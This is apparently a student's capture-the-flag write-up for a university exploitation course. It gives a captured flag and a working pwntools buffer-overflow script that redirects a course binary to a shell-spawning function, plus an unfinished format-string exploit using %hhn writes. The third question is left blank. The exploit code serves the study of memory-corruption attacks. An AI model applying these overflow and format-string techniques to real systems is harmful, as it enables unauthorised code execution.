Yanlin, z5520011

# Exploitation:

## Question 1:

FLAG: FLAG{eyJhbGciOiJIUzI1NiJ9.eyJjaGFsIjoiNi1hZHZlbnR1cmUiLCJpcCI6IjEwMy4yMS4xMzQuMzgiLCJzZXNzaW9uIjoiMDgxMjg4NTYtMTc0OS00NzFkLTg2NzMtMDZkYjU5M2NkYTA2In0.y4fUVNV8D9-BtWBHbRZJOGfQQWKBIvPBgIfv6l5vP8c}

Writeup:

- I see that vuln takes the buffer in main and used it to string concat with the local variable in vuln that stores this default string 'Hey its me Rin!!'.
- I know that the strcat would do something like 'Hey its me Rin!!' + whatever was on main's buffer. 
- Since it is concatenating with vuln's local variable, I know I can buffer overflow it and change vuln's rip to win's address, to get the remote shell, which contains the flag.
- So, I know that the local variable in vuln starts at rbp-0x30, so all i need to do is take 0x30 minus the length of this 'Hey its me Rin!!', then add fillers for RBP (length of 8), and finally add the win address, which changes the vuln's rip.

```python
from pwn import *

host = '6447.lol'
port = '6002'
local = './binaries/adventure/adventure'

p = remote(host, port)
# p = process(local)
p.recvuntil(b'@')
ext = p.recvuntil(b'\n', drop=True).strip()
win_addr = int(ext, 16)
print(hex(win_addr))
default_str = 'Hey its me Rin!!'
print(len(default_str))
payload = b'A' * ((0x30) - len(default_str) + 8) + p64(win_addr)
p.sendline(payload);
p.interactive()

```

## Question 2:

FLAG:

Writeup:

- I noticed that this is a format string exploit due to a printf in rewrite function accepting a single parameter that is from the user's input.
- I initially tried to rewrite the GOT entry of stack_chk_fail, but later realized that I had no way of tampering with the canary on the stack.
- So, I decided to try rewriting one of the function rip but realized I was writing the something else besides the function rip from the stack.
- This then lead to my examining what stack address can be leaked from the format string exploit.
- However, at the last minute, i think i could've overflow the buffer that was pass into rewrite function, which would eventually tamper with the canary, and ultimately triggering the stack_chk_fail function call...
```python
from pwn import *

host = '6447.lol'
port = '6001'
local = './binaries/2025gradjob/2025gradjob'

# context.log_level = "error"
# for i in range(40):
# 	p = process("./binaries/2025gradjob/2025gradjob")
# 	# p.recvuntil(b'@')
# 	# flag_addr  = p.recvline().strip().split(b' ')[0]
# 	# payload = b'.' * (0x100 - 0x80) + f'%{i}$p...AAAABBBB'.ljust(16, 'h').encode()
# 	# p.sendline(payload);

# 	# p.recvuntil(b'\n\n')
# 	# print(f'{i} '.encode() + p.recv(4096))

# 	p.recvuntil(b'before you.\n')
# 	payload = f'%{i}$p...AAAABBBB'.encode()
# 	p.sendline(payload)
# 	# p.recvuntil(b'improved Bee Movie')

# 	p.recvuntil(b'\x1b[33mBee Movie\x1b[0m.\n')
# 	print(f'{i}'.encode() + p.recvline())
# 	p.close()

# p = remote(host, port)
p = process(local)

WIN = 0x4011d6
rewrite_rip = 0x401252

p.recvuntil(b'before you.\n')
stack_ptr = 10 + 11
# leak_addr = f'%{stack_ptr + 11}$p'.encode()

fmt = f'%{0xd6}c%{stack_ptr}$hhn'
fmt += f'%{(0x11 - 0xd6) & 0xff}c%{stack_ptr + 1}$hhn'
fmt += f'%{(0x40 - 0x11) & 0xff}c%{stack_ptr + 2}$hhn'
fmt += f'%{(0x00 - 0x40) & 0xff}c%{stack_ptr + 3}$hhn'
fmt += f'%{stack_ptr + 4}$hhn'
fmt += f'%{stack_ptr + 5}$hhn'
fmt += f'%{stack_ptr + 6}$hhn'
fmt += f'%{stack_ptr + 7}$hhn'

print(fmt)
print(len(fmt))
payload = fmt.ljust(88).encode()
# payload = (leak_addr + fmt).ljust(88).encode()
fmt_dest = b'A'* 8 + p64(rewrite_rip) + p64(rewrite_rip + 1) + p64(rewrite_rip + 2) + p64(rewrite_rip + 3) + p64(rewrite_rip + 4) + p64(rewrite_rip + 5) + p64(rewrite_rip + 6) + p64(rewrite_rip + 7)
payload += fmt_dest

p.sendline(payload)

p.interactive()

```

## Question 3:

FLAG:

Writeup:

-

```python


```
